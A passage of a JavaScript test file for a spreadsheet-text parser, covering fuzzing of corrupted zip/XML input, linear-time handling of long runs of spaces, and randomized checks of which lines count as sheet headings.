      else if (mode === 2) s = s.slice(0, at) + "<" + s.slice(at);
      else if (mode === 3) s = s.slice(0, at) + String.fromCharCode(rnd(128)) + s.slice(at);
      else s = s.slice(0, at) + s.slice(at, at + 1 + rnd(40)).repeat(1 + rnd(30)) + s.slice(at);
      p.data = s;
    }
    run(writeZip(parts));
  }
  const raw = fs.readFileSync(FIXTURE);
  for (let i = 0; i < 300; i++) {
    const b = Buffer.from(raw);
    for (let j = 1 + rnd(5); j > 0; j--) b[rnd(b.length)] = rnd(256);
    run(rnd(4) === 0 ? b.subarray(0, rnd(b.length)) : b);
  }
  assert.ok(results > 300, "most damage to the XML still leaves something to read (" + results + ")");
  assert.ok(errors > 0);
});

// ---------- F073: a long run of spaces in a line is not read in quadratic time ----------

test("a cell with 150,000 spaces in its middle is parsed in linear time; only spaces and tabs at its ends are trimmed (F073)", T, () => {
  const nbsp = String.fromCharCode(0xa0);
  const run = " ".repeat(150000);
  const t0 = Date.now();
  const r = parseSheetsText("a,b\nx" + run + "y , 2 ");
  const ms = Date.now() - t0;
  assert.ok(ms < 2000, "took " + ms + " ms");
  assert.deepEqual(r.sheets[0].rows, [["a", "b"], ["x" + run + "y", 2]]);
  // tabs at the ends of a cell of a tab-separated sheet are the separators, spaces are padding
  assert.deepEqual(parseSheetsText("a\tb\tc\n x \t\t 2 ").sheets[0].rows, [["a", "b", "c"], ["x", null, 2]]);
  // a no-break space is text, not padding: it is kept at the end of a cell
  assert.deepEqual(parseSheetsText("a\nx" + nbsp + " \n" + nbsp + "y").sheets[0].rows, [["a"], ["x" + nbsp], [nbsp + "y"]]);
});

test("a line that is only # and 150,000 spaces is a row, read in linear time (F073)", T, () => {
  const run = " ".repeat(150000);
  const t0 = Date.now();
  const one = parseSheetsText("a,b\n#" + run + "\n1,2");
  const two = parseSheetsText("a,b\n## " + run + "\n1,2");
  const ms = Date.now() - t0;
  assert.ok(ms < 2000, "took " + ms + " ms");
  assert.deepEqual(one.sheets.map((s) => s.name), ["Sheet1"]);
  assert.deepEqual(one.sheets[0].rows, [["a", "b"], ["#"], [1, 2]]);
  assert.deepEqual(two.sheets[0].rows, [["a", "b"], ["##"], [1, 2]]);
});

test("which lines are headings: the same as the pattern ^#{1,2}[ \\t]+(.*\\S)[ \\t]*$ with # alone needing no cell separator", T, () => {
  const alphabet = ["#", "#", " ", " ", "\t", "a", "b", ",", String.fromCharCode(0xa0), String.fromCharCode(0x2028), "="];
  let seed = 7;
  const rnd = (n) => {
    seed = (seed * 1103515245 + 12345) & 0x7fffffff;
    return seed % n;
  };
  let headings = 0;
  for (let i = 0; i < 4000; i++) {
    let line = rnd(3) ? "#" : "";
    for (let k = rnd(7); k > 0; k--) line += alphabet[rnd(alphabet.length)];
    const m = /^(#{1,2})[ \t]+(.*\S)[ \t]*$/.exec(line);
    const want = m && !(m[1] === "#" && /[,\t]/.test(m[2])) ? m[2] : null;
    const r = parseSheetsText(line + "\nq");
    if (want === null) assert.deepEqual(r.sheets.map((s) => s.name), ["Sheet1"], JSON.stringify(line));
    else {
      headings++;
      assert.deepEqual(r.sheets.map((s) => s.name), [want], JSON.stringify(line));
    }
  }
  assert.ok(headings > 100, "headings tried: " + headings);
});
